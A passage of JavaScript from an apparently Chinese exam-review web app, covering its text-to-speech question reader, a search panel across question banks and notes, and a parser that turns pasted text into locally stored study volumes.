    try { speechSynthesis.speak(u); } catch (e) { ttsStop(); }
  }

  function ttsAfterRead(g) {
    if (g !== TTS.gen || !TTS.on) return;
    var wait = Math.max(0, Number(TTS.opt.gap) || 0);
    TTS.timer = setTimeout(function () {
      if (g !== TTS.gen || !TTS.on) return;
      /* 停在这一题等着：暂停时不越位念下一题，恢复后再接上 */
      if (TTS.paused) { TTS.pendingNext = true; return; }
      ttsAdvance(g);
    }, wait);
  }

  function ttsAdvance(g) {
    if (g !== TTS.gen || !TTS.on) return;
    if (TTS.i + 1 >= TTS.items.length) {
      TTS.on = false; TTS.paused = false; TTS.pendingNext = false;
      renderTts();
      flashNav("这一范围播完了");
      return;
    }
    TTS.i++;
    ttsSpeakCurrent();
  }

  function ttsToggle() {
    if (!TTS.items.length) { flashNav("没有可播的题"); return; }
    if (!TTS.on) {
      /* 本站引擎第一次要下 90MB（走国内直连），别让人干等：先用系统语音开口，引擎在后台装，装好下一题自动换成本站音色 */
      if (isLocalVoice() && window.TTSLocal && !TTSLocal.ready()) {
        TTS.wantLocal = true;
        flashNav("本站引擎在后台装（约 90MB，国内直连，一两分钟），先用系统语音念");
        ttsLocalBoot();
        ttsSpeakCurrent();
        return;
      }
      ttsSpeakCurrent();
      return;
    }
    if (TTS.paused) {
      TTS.paused = false;
      try { speechSynthesis.resume(); } catch (e) { }
      if (window.TTSLocal) { try { TTSLocal.resume(); } catch (e) { } }
      if (VP.audio && VP.audio.src) {
        try { var pp = VP.audio.play(); if (pp && pp.catch) pp.catch(function () { }); } catch (e) { }
      }
      renderTts();
      if (TTS.pendingNext) { TTS.pendingNext = false; ttsAdvance(TTS.gen); }
    } else {
      TTS.paused = true;
      if (TTS.timer) { clearTimeout(TTS.timer); TTS.timer = null; TTS.pendingNext = true; }
      try { speechSynthesis.pause(); } catch (e) { }
      if (window.TTSLocal) { try { TTSLocal.pause(); } catch (e) { } }
      if (VP.audio && !VP.audio.paused) { try { VP.audio.pause(); } catch (e) { } }
      renderTts();
    }
  }

  function ttsStop() {
    TTS.on = false; TTS.paused = false; TTS.pendingNext = false; TTS.gen++;
    TTS.blk = null;
    if (TTS.timer) { clearTimeout(TTS.timer); TTS.timer = null; }
    try { speechSynthesis.cancel(); } catch (e) { }
    if (window.TTSLocal) { try { TTSLocal.stop(); } catch (e) { } }
    vpStop();
    renderTts();
  }

  function ttsGo(d) {
    if (!TTS.items.length) return;
    var was = TTS.on;
    TTS.gen++;
    if (TTS.timer) { clearTimeout(TTS.timer); TTS.timer = null; }
    try { speechSynthesis.cancel(); } catch (e) { }
    /* 块包按块跳：前一块 / 后一块，别在块中间来回放同一段 */
    var uri = String(TTS.opt.voiceURI || "");
    var bset = uri.indexOf("pack:") === 0 ? uri.slice(5) : "";
    var bpack = bset ? VP.packs[bset] : null;
    var q0 = TTS.items[TTS.i];
    var bb = (bpack && bpack.blocks && q0) ? vpBlkBounds(bpack, q0, bset) : null;
    if (bb) {
      var n = TTS.items.length;
      var to = d > 0 ? bb.end + 1 : bb.start - 1;
      if (to < 0) to = 0;
      if (to >= n) to = n - 1;
      TTS.i = to;
    } else {
      TTS.i = (TTS.i + d + TTS.items.length) % TTS.items.length;
    }
    if (was) ttsSpeakCurrent(); else { TTS.blk = null; renderTts(); }
  }

  function ttsBind() {
    var ov = document.getElementById("ttsOv");
    if (!ov) return;
    ttsLoad();
    var sc = document.getElementById("ttsScope");
    if (sc) sc.addEventListener("change", function () {
      TTS.opt.scope = sc.value; ttsSave();
      ttsStop();
      TTS.items = ttsScopeItems(TTS.opt.scope);
      TTS.i = 0;
      renderTts();
    });
    Array.prototype.forEach.call(ov.querySelectorAll("[data-tts-body]"), function (b) {
      b.addEventListener("click", function () {
        if (String(TTS.opt.voiceURI || "").indexOf("pack:") === 0) {
          flashNav("语音包按整题朗读（题干·选项·答案），这几项只对本机合成生效");
          return;
        }
        TTS.opt.body = b.getAttribute("data-tts-body");
        ov.querySelectorAll("[data-tts-body]").forEach(function (x) { x.classList.toggle("on", x === b); });
        ttsSave(); ttsRateLabel(TTS.opt.rate); renderTts();
      });
    });
    Array.prototype.forEach.call(ov.querySelectorAll("[data-tts-rate]"), function (b) {
      b.addEventListener("click", function () {
        TTS.opt.rate = Number(b.getAttribute("data-tts-rate")) || 1;
        ov.querySelectorAll("[data-tts-rate]").forEach(function (x) { x.classList.toggle("on", x === b); });
        if (VP.audio) {
          try { VP.audio.playbackRate = Math.max(0.5, Math.min(4, TTS.opt.rate)); } catch (e) { }
        }
        ttsSave();
      });
    });
    /* 语速滑杆：0.5–6.0 连续可调，拖动即生效；旁边数字框能直接填到 8 倍 */
    var rt = document.getElementById("ttsRate");
    var rn = document.getElementById("ttsRateNum");
    var setRate = function (v, from) {
      var x = Math.max(0.25, Math.min(8, Number(v) || 1));
      TTS.opt.rate = x;
      ttsRateLabel(x);
      if (rt && from !== "range") rt.value = String(Math.min(8, Math.max(0.5, x)));
      if (rn && from !== "num") rn.value = String(x);
      if (VP.audio) {
        try { VP.audio.playbackRate = Math.max(0.5, Math.min(4, x)); } catch (e) { }
      }
      ttsSave();
    };
    if (rt) {
      rt.value = String(Math.min(8, Math.max(0.5, TTS.opt.rate || 1)));
      ttsRateLabel(rt.value);
      rt.addEventListener("input", function () { setRate(rt.value, "range"); });
      /* 松手才重读：拖动的每一格都重读会吵，松手时从当前题重新念 */
      rt.addEventListener("change", function () {
        setRate(rt.value, "range");
        if (TTS.on && !TTS.paused) {
          var q0 = TTS.items[TTS.i];
          if (q0 && !vpPackOf(q0)) { ttsSpeakCurrent(); }
        }
      });
    }
    if (rn) {
      rn.value = String(TTS.opt.rate || 1);
      var commitNum = function () {
        setRate(rn.value, "num");
        if (TTS.on && !TTS.paused) {
          var q1 = TTS.items[TTS.i];
          if (q1 && !vpPackOf(q1)) { ttsSpeakCurrent(); }
        }
      };
      rn.addEventListener("change", commitNum);
      rn.addEventListener("keydown", function (e) { if (e.key === "Enter") { e.preventDefault(); commitNum(); } });
    }
    var gp = document.getElementById("ttsGap");
    if (gp) gp.addEventListener("change", function () { TTS.opt.gap = Number(gp.value) || 0; ttsSave(); });
    /* 极速背题：只念题干和正确选项，5 倍速、题间不停，一键把几个开关一起拨到位（嫌快就把倍率往下拉） */
    var tb = document.getElementById("ttsTurbo");
    if (tb) tb.addEventListener("click", function () {
      TTS.opt.body = "ans";
      TTS.opt.rate = 5;
      TTS.opt.gap = 0;
      TTS.opt.repeat = 1;
      ov.querySelectorAll("[data-tts-body]").forEach(function (x) {
        x.classList.toggle("on", x.getAttribute("data-tts-body") === "ans");
      });
      if (rt) rt.value = "5";
      if (rn) rn.value = "5";
      if (gp) gp.value = "0";
      if (rp) rp.value = "1";
      setRate(5);
      tb.classList.add("on");
      setTimeout(function () { tb.classList.remove("on"); }, 600);
      if (TTS.on && !TTS.paused) {
        var q2 = TTS.items[TTS.i];
        if (q2 && !vpPackOf(q2)) ttsSpeakCurrent();
      }
    });
    var rp = document.getElementById("ttsRepeat");
    if (rp) rp.addEventListener("change", function () { TTS.opt.repeat = Number(rp.value) || 1; ttsSave(); });
    var od = document.getElementById("ttsOrder");
    if (od) od.addEventListener("change", function () {
      TTS.opt.order = od.value; ttsSave();
      ttsStop();
      TTS.items = ttsScopeItems(TTS.opt.scope);
      TTS.i = 0;
      renderTts();
    });
    var vl = document.getElementById("ttsVeil");
    if (vl) vl.addEventListener("change", function () { TTS.opt.veil = vl.checked; ttsSave(); renderTts(); });
    var vc = document.getElementById("ttsVoice");
    if (vc) vc.addEventListener("change", function () {
      TTS.opt.voiceURI = vc.value;
      if (vc.value.indexOf("pack:") === 0) {
        var sk = vc.value.slice(5);
        vpEnsure(sk);
        TTS.opt.scope = "set:" + sk;
      }
      if (vc.value === LOCAL_VOICE) ttsLocalBoot();
      TTS.voice = TTS.voices.filter(function (v) { return v.voiceURI === vc.value; })[0] || TTS.voice;
      ttsSave();
      ttsStop();
      ttsRateLabel(TTS.opt.rate);
      TTS.items = ttsScopeItems(TTS.opt.scope);
      TTS.i = 0;
      ttsFillScopes();
      ttsPackUI();
      renderTts();
    });
    var on = function (id, fn) { var el = document.getElementById(id); if (el) el.addEventListener("click", fn); };
    on("ttsPlay", ttsToggle);
    on("ttsStop", ttsStop);
    on("ttsPrev", function () { ttsGo(-1); });
    on("ttsNext", function () { ttsGo(1); });
    on("ttsMark", function () {
      var q = TTS.items[TTS.i];
      if (!q) return;
      var at = store.mark.indexOf(q.id);
      if (at > -1) store.mark.splice(at, 1); else store.mark.push(q.id);
      persist();
      flashNav(at > -1 ? "已取消标记" : "已标记本题，回题库按「标记」能筛出来");
    });
    on("ttsJump", function () {
      var q = TTS.items[TTS.i];
      if (!q) return;
      var idx = -1;
      (S.items || []).forEach(function (x, i) { if (x.id === q.id) idx = i; });
      if (idx < 0) { flashNav("这题不在当前做题范围里，先切到同一套"); return; }
      closeOverlay("ttsOv");
      switchCaseTab("drill");
      S.i = idx;
      renderAll();
    });
    if (window.speechSynthesis) {
      speechSynthesis.onvoiceschanged = function () { ttsFillVoices(); };
      ttsFillVoices();
    }
    /* 空格暂停/继续：只在播报面板打开时接管，别抢做题台的快捷键 */
    document.addEventListener("keydown", function (e) {
      if (ov.hidden) return;
      if (e.code !== "Space") return;
      var t = e.target.tagName;
      if (t === "INPUT" || t === "TEXTAREA" || t === "SELECT") return;
      e.preventDefault();
      ttsToggle();
    });
    /* 关面板即停：别让声音跟着跑到别的页面 */
    var x = ov.querySelector('[data-close="ttsOv"]');
    if (x) x.addEventListener("click", ttsStop);
    ttsPackUI();
  }
  ttsBind();

  /* ---------- 全库检索：范围可选（全部 / 某一例 / 某一套）、题型可选、命中高亮 ---------- */
  function scopeLabel(v) {
    if (v === "all") return "全部题库";
    if (v === "doc") return "复习卷（史纲 + 毛选）";
    if (v === "notes") return "全部学习记录";
    if (v.indexOf("notes:") === 0) {
      var nt = (DATA.notes && DATA.notes.tracks) || [];
      var hit = nt.filter(function (t) { return t.id === v.slice(6); })[0];
      return hit ? "笔记 · " + hit.name : "学习记录";
    }
    if (v.indexOf("case:") === 0) {
      var ck = v.slice(5);
      return CASES[ck] ? CASES[ck].name : v;
    }
    if (v.indexOf("bank:") === 0) return shortBankName(v.slice(5));
    return v;
  }
  function buildScopeOptions() {
    var sel = document.getElementById("sScope");
    if (!sel || sel.getAttribute("data-built") === "1") return;
    var html = '<option value="all">全部题库（' + allItems().length + ' 题）</option>';
    Object.keys(CASES).forEach(function (ck) {
      var n = (((STATS || {}).cases || {})[ck]) || 0;
      if (!n) return;
      html += '<option value="case:' + ck + '">' + esc(CASES[ck].name) + '（' + n + '）</option>';
    });
    if (SETS.length) {
      html += '<optgroup label="按套">';
      SETS.forEach(function (s) {
        var n = (((DATA.banks || {})[s.key]) || {}).n || 0;
        html += '<option value="bank:' + esc(s.key) + '">套 · ' + esc(s.name) +
          '（' + n + ' 题 · ' + esc(s.uploaded) + '）</option>';
      });
      html += '</optgroup>';
    }
    var per = [];
    Object.keys(CASES).forEach(function (ck) {
      if (ck === "E") return;
      CASES[ck].banks.forEach(function (bk) {
        var n = (((DATA.banks || {})[bk]) || {}).n || 0;
        if (n) per.push('<option value="bank:' + esc(bk) + '">库 · ' + esc(shortBankName(bk)) + '（' + n + '）</option>');
      });
    });
    if (per.length) html += '<optgroup label="按库">' + per.join("") + '</optgroup>';
    if (DATA.notes && DATA.notes.items) {
      html += '<optgroup label="学习记录"><option value="notes">全部笔记（' + DATA.notes.items.length + ' 条）</option>';
      DATA.notes.tracks.forEach(function (t) {
        var n = DATA.notes.items.filter(function (x) { return x.track === t.id; }).length;
        if (n) html += '<option value="notes:' + esc(t.id) + '">' + esc(t.name) + '（' + n + ' 条）</option>';
      });
      html += '</optgroup>';
    }
    sel.innerHTML = html;
    sel.setAttribute("data-built", "1");
  }
  function searchPool() {
    var sc = (document.getElementById("sScope") || {}).value || "all";
    var ty = (document.getElementById("sType") || {}).value || "all";
    var pool;
    if (sc === "notes") pool = (DATA.notes && DATA.notes.items) || [];
    else if (sc.indexOf("notes:") === 0) pool = ((DATA.notes && DATA.notes.items) || []).filter(function (n) { return n.track === sc.slice(6); });
    else if (sc.indexOf("case:") === 0) pool = buildCaseItems(sc.slice(5), "all");
    else if (sc.indexOf("bank:") === 0) pool = allItems().filter(function (q) { return q.b === sc.slice(5); });
    else pool = allItems();
    if (ty !== "all") pool = pool.filter(function (q) { return q.t === ty; });
    return pool;
  }
  /* ---------- 搜题面板：图形化磁贴（大分类 → 小模块 → 结果） ---------- */
  var TILE_ICON = {A: "①", B: "②", C: "③", D: "④", F: "⑤", G: "⑥", E: "＋"};

  function searchScopeNow() {
    return (document.getElementById("sScope") || {}).value || "all";
  }

  function caseCount(ck) {
    var c = (STATS && STATS.cases) || null;
    if (c) return c[ck] || 0;
    var n = 0, banks = (CASES[ck] || {}).banks || [];
    banks.forEach(function (bk) { n += ((DATA.banks || {})[bk] || {}).n || 0; });
    return n;
  }

  function renderSearchTiles() {
    var box = document.getElementById("sTiles");
    if (!box) return;
    var hasStats = !!(STATS && STATS.total);
    var total = hasStats ? STATS.total : 0;
    var nb = Object.keys(DATA.banks || {}).length;
    var now = searchScopeNow();
    var h = '<button class="stile' + (now === "all" ? " on" : "") + '" data-scope="all">' +
      '<em>▦</em><b>全部题库</b><i>' +
      (hasStats ? total + ' 题 · ' + nb + ' 库' : '按库刷 · 分段刷') + '</i></button>';
    Object.keys(CASES).forEach(function (ck) {
      var n = caseCount(ck);
      if (n <= 0 && hasStats) return;
      h += '<button class="stile' + (now === "case:" + ck ? " on" : "") + '" data-scope="case:' + ck + '">' +
        '<em>' + (TILE_ICON[ck] || "·") + '</em>' +
        '<b>' + esc(CASES[ck].name.replace(/^第.例\s*·\s*/, "")) + '</b>' +
        '<i>' + (n > 0 ? n + ' 题' : '—') + '</i></button>';
    });
    if (DATA.notes && DATA.notes.items && DATA.notes.items.length) {
      h += '<button class="stile' + (now.indexOf("notes") === 0 ? " on" : "") + '" data-scope="notes">' +
        '<em>✎</em><b>学习记录</b><i>' + DATA.notes.items.length + ' 条</i></button>';
    }
    h += '<button class="stile' + (now === "doc" ? " on" : "") + '" data-scope="doc">' +
      '<em>▤</em><b>复习卷</b><i>' + (DOCS.vols ? DOCS.vols + " 卷 · " + DOCS.items.length + " 条" : "史纲 · 毛选") +
      '</i></button>';
    box.innerHTML = h;
    renderSearchSub();
  }

  function renderSearchSub() {
    var box = document.getElementById("sSub");
    if (!box) return;
    var sc = searchScopeNow();
    var ck = sc.indexOf("case:") === 0 ? sc.slice(5) : "";
    if (!ck) { box.hidden = true; box.innerHTML = ""; return; }
    var banks = (CASES[ck] || {}).banks || [];
    var h = '<button class="schip' + (sc === "case:" + ck ? " on" : "") +
      '" data-scope="case:' + ck + '">这个例全部 · ' + caseCount(ck) + '</button>';
    banks.forEach(function (bk) {
      var n = ((DATA.banks || {})[bk] || {}).n || 0;
      if (!n) return;
      h += '<button class="schip' + (sc === "bank:" + bk ? " on" : "") + '" data-scope="bank:' + esc(bk) + '">' +
        esc(shortBankName(bk)) + ' · ' + n + '</button>';
    });
    box.innerHTML = h;
    box.hidden = false;
  }

  function setSearchScope(v) {
    var sel = document.getElementById("sScope");
    if (!sel) return;
    buildScopeOptions();
    var has = false;
    Array.prototype.forEach.call(sel.options, function (o) { if (o.value === v) has = true; });
    if (!has) {
      var o = document.createElement("option");
      o.value = v;
      o.textContent = scopeLabel(v);
      sel.appendChild(o);
    }
    sel.value = v;
    renderSearchTiles();
    var inp = document.getElementById("sInput");
    var meta = document.getElementById("sMeta");
    if (inp && inp.value.trim()) { runSearch(); return; }
    if (meta) meta.textContent = "范围：" + scopeLabel(v) + " · 输入关键词即搜；点「去做」直达那道题。";
    var list = document.getElementById("sList");
    if (list) list.innerHTML = "";
  }

  function syncSearchMode() {
    var card = document.querySelector("#searchOv .ovcard");
    var inp = document.getElementById("sInput");
    if (!card || !inp) return;
    card.classList.toggle("searching", !!inp.value.trim());
  }

  /* ---------- 复习卷也进搜索：条目卷逐条、长文卷逐段 ---------- */
  var DOCS = { items: null, p: null, vols: 0 };

  function ensureDocs() {
    if (DOCS.items) return Promise.resolve(DOCS.items);
    if (DOCS.p) return DOCS.p;
    DOCS.p = volFetch("data/knowledge/index.json").then(function (idx) {
      var vs = (idx && idx.volumes) || [];
      DOCS.vols = vs.length;
      return Promise.all(vs.map(function (v) {
        return volFetch("data/knowledge/" + v.file).then(function (j) {
          return { meta: v, data: j };
        }).catch(function () { return null; });
      }));
    }).then(function (arr) {
      var items = [];
      arr.forEach(function (x) {
        if (!x) return;
        var vid = x.meta.id, vtitle = x.meta.title, j = x.data || {};
        (j.sections || []).forEach(function (s) {
          (s.items || []).forEach(function (it) {
            var body = it.text || "";
            var det = (it.detail || []).join("");
            items.push({
              vid: vid, vtitle: vtitle, where: s.title || "", no: it.n || "",
              unit: s.id, text: body + det, head: body || det.slice(0, 40)
            });
          });
        });
        (j.articles || []).forEach(function (a) {
          (a.paras || []).forEach(function (pp, i) {
            items.push({
              vid: vid, vtitle: vtitle, where: a.title || "", no: String(i + 1),
              unit: a.id, text: String(pp), head: String(pp)
            });
          });
        });
      });
      DOCS.items = items;
      return items;
    });
    return DOCS.p;
  }

  function runDocSearch(raw, kws) {
    var meta = document.getElementById("sMeta");
    var list = document.getElementById("sList");
    if (!list) return;
    if (!DOCS.items) {
      if (meta) meta.textContent = "复习卷第一次检索要取全文，稍等…";
      ensureDocs().then(function () { runDocSearch(raw, kws); }).catch(function (e) {
        if (meta) meta.textContent = "复习卷没取下来：" + ((e && e.message) || e) + "（题库照常能搜）";
      });
      return;
    }
    var hits = DOCS.items.filter(function (d) {
      var hay = (d.text + " " + d.vtitle + " " + d.where).toLowerCase();
      for (var i = 0; i < kws.length; i++) if (hay.indexOf(kws[i]) < 0) return false;
      return true;
    });
    if (meta) meta.textContent = "复习卷 · 命中 " + hits.length + " / " + DOCS.items.length + " 条（条目卷按条、长文卷按段）";
    list.innerHTML = hits.slice(0, 60).map(function (d) {
      return '<div class="srow sr4">' +
        '<span class="dvt">' + (d.vid === "mao-articles" ? "长文" : "条目") + '</span>' +
        '<span class="mono">' + esc(d.no || "—") + '</span>' +
        '<span class="mono" style="color:#0B4A3A">' + esc(shortVolName(d.vtitle)) + '</span>' +
        '<span class="cut" title="' + esc(d.vtitle + " · " + d.where) + '">' +
        hl(d.head, kws) + '<i class="sk"> · ' + esc(d.where) + '</i></span>' +
        '<button class="go s-doc" data-vid="' + esc(d.vid) + '">去看</button></div>';
    }).join("") || '<div class="empty">复习卷里没有命中，换个词，或把范围切到「全部题库」。</div>';
    Array.prototype.forEach.call(list.querySelectorAll(".s-doc"), function (b) {
      b.addEventListener("click", function () {
        var root = window.__LD_ENTRY_MOD__ ? "../../" : "./";
        location.href = root + "m/vol-" + b.getAttribute("data-vid") + "/";
      });
    });
  }

  function shortVolName(t) {
    if (!t) return "复习卷";
    if (t.indexOf("近现代史") >= 0) return "史纲";
    if (t.indexOf("毛泽东") >= 0) return "毛选";
    return t.slice(0, 6);
  }

  function openSearch(scope) {
    buildScopeOptions();
    if (scope) {
      var sel = document.getElementById("sScope");
      if (sel) sel.value = scope;
    }
    renderSearchTiles();
    openOverlay("searchOv");
    var inp = document.getElementById("sInput");
    setTimeout(function () { try { inp.focus(); } catch (e) {} }, 30);
    syncSearchMode();
    if (inp.value.trim()) runSearch();
  }
  function hl(text, kws) {
    var s = esc(text);
    kws.forEach(function (k) {
      if (!k) return;
      var re = new RegExp("(" + k.replace(/[.*+?^${}()|[\]\\]/g, "\\$&") + ")", "gi");
      s = s.replace(re, "<mark>$1</mark>");
    });
    return s;
  }
  function runSearch() {
    var scNow = (document.getElementById("sScope") || {}).value || "all";
    var kwNow = ((document.getElementById("sInput") || {}).value || "").trim();
    syncSearchMode();
    /* 搜题库要遍历全库：第一次搜先把题取齐，取的过程中给个明确提示，别让人以为搜不到 */
    if (kwNow && String(scNow).indexOf("notes") !== 0 && scNow !== "doc" && !LQ.total) {
      bankWaiting("搜索要遍历全库，第一次稍等");
      ensureBanks(["__all__"]).then(function () {
        bankWaited();
        runSearch();
      }).catch(function (e) {
        bankWaited();
        flashNav("题库没取下来：" + ((e && e.message) || e));
      });
      return;
    }
    buildScopeOptions();
    var raw = document.getElementById("sInput").value.trim();
    syncSearchMode();
    var list = document.getElementById("sList");
    var meta = document.getElementById("sMeta");
    if (!raw) {
      list.innerHTML = "";
      meta.textContent = "当前范围：" + scopeLabel(scNow) +
        " · 输入关键词即搜（题干 / 选项 / 答案 / 知识点 / 题号），多个词用空格隔开。";
      return;
    }
    var kws = raw.toLowerCase().split(/\s+/).filter(Boolean);
    if (scNow === "doc") { runDocSearch(raw, kws); return; }
    var pool = searchPool();
    if (scNow === "notes" || scNow.indexOf("notes:") === 0) {
      var nhits = pool.filter(function (n) {
        var hay = [n.t, n.src, n.d, (n.tags || []).join(" "), (n.pts || []).join(" "), (n.cmd || []).join(" ")].join(" ").toLowerCase();
        for (var i = 0; i < kws.length; i++) if (hay.indexOf(kws[i]) < 0) return false;
        return true;
      });
      meta.textContent = scopeLabel(scNow) + " · 命中 " + nhits.length + " / " + pool.length + " 条";
      list.innerHTML = nhits.slice(0, 80).map(function (n) {
        return '<div class="srow sr4">' +
          '<span class="dvt">笔记</span>' +
          '<span class="mono">' + esc(n.d || "—") + '</span>' +
          '<span class="mono" style="color:#0B4A3A">' + esc((n.tags || [])[0] || "—") + '</span>' +
          '<span class="cut" title="' + esc(n.src || "") + '">' + hl(n.t, kws) + '<i class="sk"> · ' + esc(n.src || "") + '</i></span>' +
          '<button class="go s-note" data-nid="' + esc(n.id) + '">去看</button></div>';
      }).join("") || '<div class="empty">这个范围里没有命中，换个关键词或把范围放到「全部题库」。</div>';
      Array.prototype.forEach.call(list.querySelectorAll(".s-note"), function (b) {
        b.addEventListener("click", function () {
          closeOverlay("searchOv");
          NT.track = "all"; NT.q = raw.toLowerCase(); NT.show = 0;
          var qi = document.getElementById("nQ"); if (qi) qi.value = raw;
          renderNotes();
          var sec = document.getElementById("notes");
          if (sec) sec.scrollIntoView({ behavior: "smooth", block: "start" });
        });
      });
      return;
    }
    var hits = pool.filter(function (q) {
      var hay = (String(q.q) + " " + (q.o || []).join(" ") + " " + (q.a || []).join(" ") + " " +
        (q.topic || "") + " " + (q.no || "") + " " + q.id + " " +
        (q.bn || "") + " " + (q.setName || "") + " " + (q.setDate || "")).toLowerCase();
      for (var i = 0; i < kws.length; i++) if (hay.indexOf(kws[i]) < 0) return false;
      return true;
    });
    var scLen = pool.length;
    var cap = 80;
    meta.textContent = scopeLabel((document.getElementById("sScope") || {}).value || "all") +
      " · 命中 " + hits.length + " / " + scLen + " 题" +
      (hits.length > cap ? "，显示前 " + cap + " 条（加词再收窄）" : "");
    list.innerHTML = hits.slice(0, cap).map(function (q) {
      var tname = (TYPE || {})[q.t] || "题";
      return '<div class="srow sr4">' +
        '<span class="dvt">' + esc(tname) + '</span>' +
        '<span class="mono">' + esc(q.no || "—") + '</span>' +
        '<span class="mono" style="color:#0B4A3A">' + esc((q.a || []).join("、") || "—") + '</span>' +
        '<span class="cut" title="' + esc(q.bn || "") + ' · ' + esc(q.topic || "") + '">' +
        hl(q.q, kws) + '<i class="sk"> · ' + esc(shortBankName(q.b)) + '</i></span>' +
        '<button class="go s-go" data-qid="' + q.id + '">去做</button></div>';
    }).join("") || '<div class="empty">这个范围里没有命中，换个关键词或把范围放到「全部题库」。</div>';
    Array.prototype.forEach.call(list.querySelectorAll(".s-go"), function (b) {
      b.addEventListener("click", function () { gotoQuestion(parseInt(b.getAttribute("data-qid"), 10)); });
    });
  }


  /* ---------- 知识卷：分型收纳 + 逐条记忆 ---------- */
  var VOL_KEY = "tikuHub.vol.v1";
  var VOL = { idx: null, vol: null, mode: "read", units: [], i: 0, sel: -1, level: 2 };
  var MIX = { units: [], vols: [] };
  var BOX_GAP = [0, 1, 3, 7, 21];

  function esc(s) {
    return String(s == null ? "" : s)
      .replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");
  }
  function volStore() {
    try { return JSON.parse(localStorage.getItem(VOL_KEY) || "{}") || {}; } catch (e) { return {}; }
  }
  function volSave(o) { try { localStorage.setItem(VOL_KEY, JSON.stringify(o)); } catch (e) {} }
  function volFetch(path) {
    return fetch(BASE + path, { cache: "no-cache" }).then(function (r) {
      if (!r.ok) throw new Error("HTTP " + r.status);
      return r.json();
    });
  }
  function volTotal(v) {
    var st = v.stats || {};
    if (typeof st.recall === "number") return st.recall;
    return (st.items || 0) + (st.paras || 0);
  }
  function volStat(vid, total) {
    var st = volStore(), done = 0, mast = 0, due = 0, now = Date.now();
    Object.keys(st).forEach(function (k) {
      if (k.indexOf(vid + ":") !== 0) return;
      var r = st[k] || {};
      done++;
      if ((r.b || 0) >= 3) mast++;
      if ((r.next || 0) <= now) due++;
    });
    if (total) due += Math.max(0, total - done);
    return { done: done, mast: mast, due: due };
  }

  /* ---------- 自建卷：粘贴即分型，存本机 ---------- */
  var LOCAL_VOL_KEY = "tikuHub.volLocal.v1";
  var LOCAL_DRAFT = { vol: null };

  function localVols() {
    try {
      var a = JSON.parse(localStorage.getItem(LOCAL_VOL_KEY) || "[]");
      return Array.isArray(a) ? a : [];
    } catch (e) { return []; }
  }
  function localVolSave(a) {
    try { localStorage.setItem(LOCAL_VOL_KEY, JSON.stringify(a)); return true; }
    catch (e) { return false; }
  }
  function allVols() {
    var built = (VOL.idx && VOL.idx.volumes) || [];
    return built.concat(localVols());
  }

  function parseVolText(raw, title, pref) {
    var lines = String(raw || "").split(/\r?\n/).map(function (t) {
      return t.replace(/\u3000/g, " ").trim();
    }).filter(function (t) { return t; });
    if (!lines.length) return null;

    var numbered = lines.filter(function (l) { return /^\d{1,3}\s*[.．、]/.test(l); }).length;
    var ratio = numbered / lines.length;
    var kind = (pref && pref !== "auto") ? pref
      : ((numbered >= 3 && ratio >= 0.3) ? "points" : "corpus");

    var vol = {
      schema: "tkh.volume/1",
      id: "local-" + Date.now().toString(36),
      kind: kind,
      kindLabel: kind === "points" ? "条目型 · 逐条记忆" : "长文型 · 分段诵读",
      title: title || "未命名知识卷",
      local: true,
      ingestedAt: new Date().toISOString().slice(0, 10),
      origin: { file: "本地粘贴", sha: "" }
    };

    if (kind === "corpus") {
      vol.articles = [{
        id: "a1", title: vol.title, when: "", src: "paste",
        paras: lines, chars: lines.join("").length
      }];
      vol.stats = {
        articles: 1, paras: lines.length,
        recall: lines.filter(function (p) { return p.length >= 18; }).length,
        chars: vol.articles[0].chars
      };
      return vol;
    }

    // points：编号从 1 重新起算的短行判为章标题；接续编号的短行只作小标题
    var sections = [], cur = null, item = null, sub = null, pending = null;
    function openSec(t) {
      cur = { id: "s" + (sections.length + 1), title: t, items: [] };
      sections.push(cur);
      sub = null;
    }
    lines.forEach(function (line) {
      var m = line.match(/^\d{1,3}\s*[.．、]\s*(.*)$/);
      if (m) {
        var n = parseInt(m[1].length ? (/^\d{1,3}/.exec(line) || [""])[0] : "0", 10);
        n = parseInt((/^\d{1,3}/.exec(line) || ["0"])[0], 10);
        if (pending) {
          if (n === 1) openSec(pending);
          else {
            if (!cur) openSec("正文");
            sub = { sub: pending, paras: [] };
            cur.items.push(sub);
          }
          pending = null;
        }
        if (!cur) openSec("正文");
        item = { id: cur.id + "-" + (/^\d{1,3}/.exec(line) || [""])[0], n: (/^\d{1,3}/.exec(line) || [""])[0], text: m[1].trim() };
        cur.items.push(item);
        return;
      }
      var isTitle = line.length <= 34 && !/^[（(]\s*\d{1,2}\s*[)）]/.test(line) &&
        !/[。；：）)”?;]$/.test(line);
      if (isTitle) {
        if (pending) {
          if (!cur) openSec("正文");
          sub = { sub: pending, paras: [] };
          cur.items.push(sub);
        }
        pending = line;
        item = null; sub = null;
        return;
      }
      var anchor = item || sub;
      if (anchor) {
        var key = ("n" in anchor) ? "detail" : "paras";
        anchor[key] = anchor[key] || [];
        anchor[key].push(line);
      } else if (cur && cur.items.length) {
        var last = cur.items[cur.items.length - 1];
        var k2 = ("n" in last) ? "detail" : "paras";
        last[k2] = last[k2] || [];
        last[k2].push(line);
      }
    });
    if (pending) {
      if (!cur) openSec("正文");
      cur.items.push({ sub: pending, paras: [] });
    }

    var items = 0, chars = 0, subs = 0;
    sections.forEach(function (sec) {
      sec.items.forEach(function (i) {
        if ("sub" in i) { subs++; chars += i.sub.length + (i.paras || []).join("").length; }
        else { items++; chars += i.text.length + (i.detail || []).join("").length; }
      });
    });
    vol.sections = sections;
    vol.stats = { sections: sections.length, items: items, recall: items, subs: subs, chars: chars };
    return vol;
  }

  function volMeta(v) {
    return {
      id: v.id, title: v.title, kind: v.kind, kindLabel: v.kindLabel,
      stats: v.stats, ingestedAt: v.ingestedAt, origin: v.origin,
      file: v.local ? "" : (v.id + ".json"), local: !!v.local
    };
  }

  function renderVolNewMsg(text, warn) {
    var el = document.getElementById("volNewMsg");
    if (!el) return;
    el.textContent = text;
    el.className = "vmsg" + (warn ? " warn" : "");
  }

  function bindVolNew() {
    var btn = document.getElementById("volNewBtn");
    var box = document.getElementById("volNew");
    if (!btn || !box) return;
    btn.addEventListener("click", function (e) {
      e.preventDefault();
      box.hidden = false;
      document.getElementById("volNewTitle").focus();
    });
    on("volNewX", "click", function () { box.hidden = true; });
    on("volNewPreview", "click", function () {
      var raw = document.getElementById("volNewBody").value;
      var title = (document.getElementById("volNewTitle").value || "").trim();
      var pref = document.getElementById("volNewKind").value;
      var vol = parseVolText(raw, title || "未命名知识卷", pref);
      if (!vol) { renderVolNewMsg("原文是空的，粘点东西进来。", true); return; }
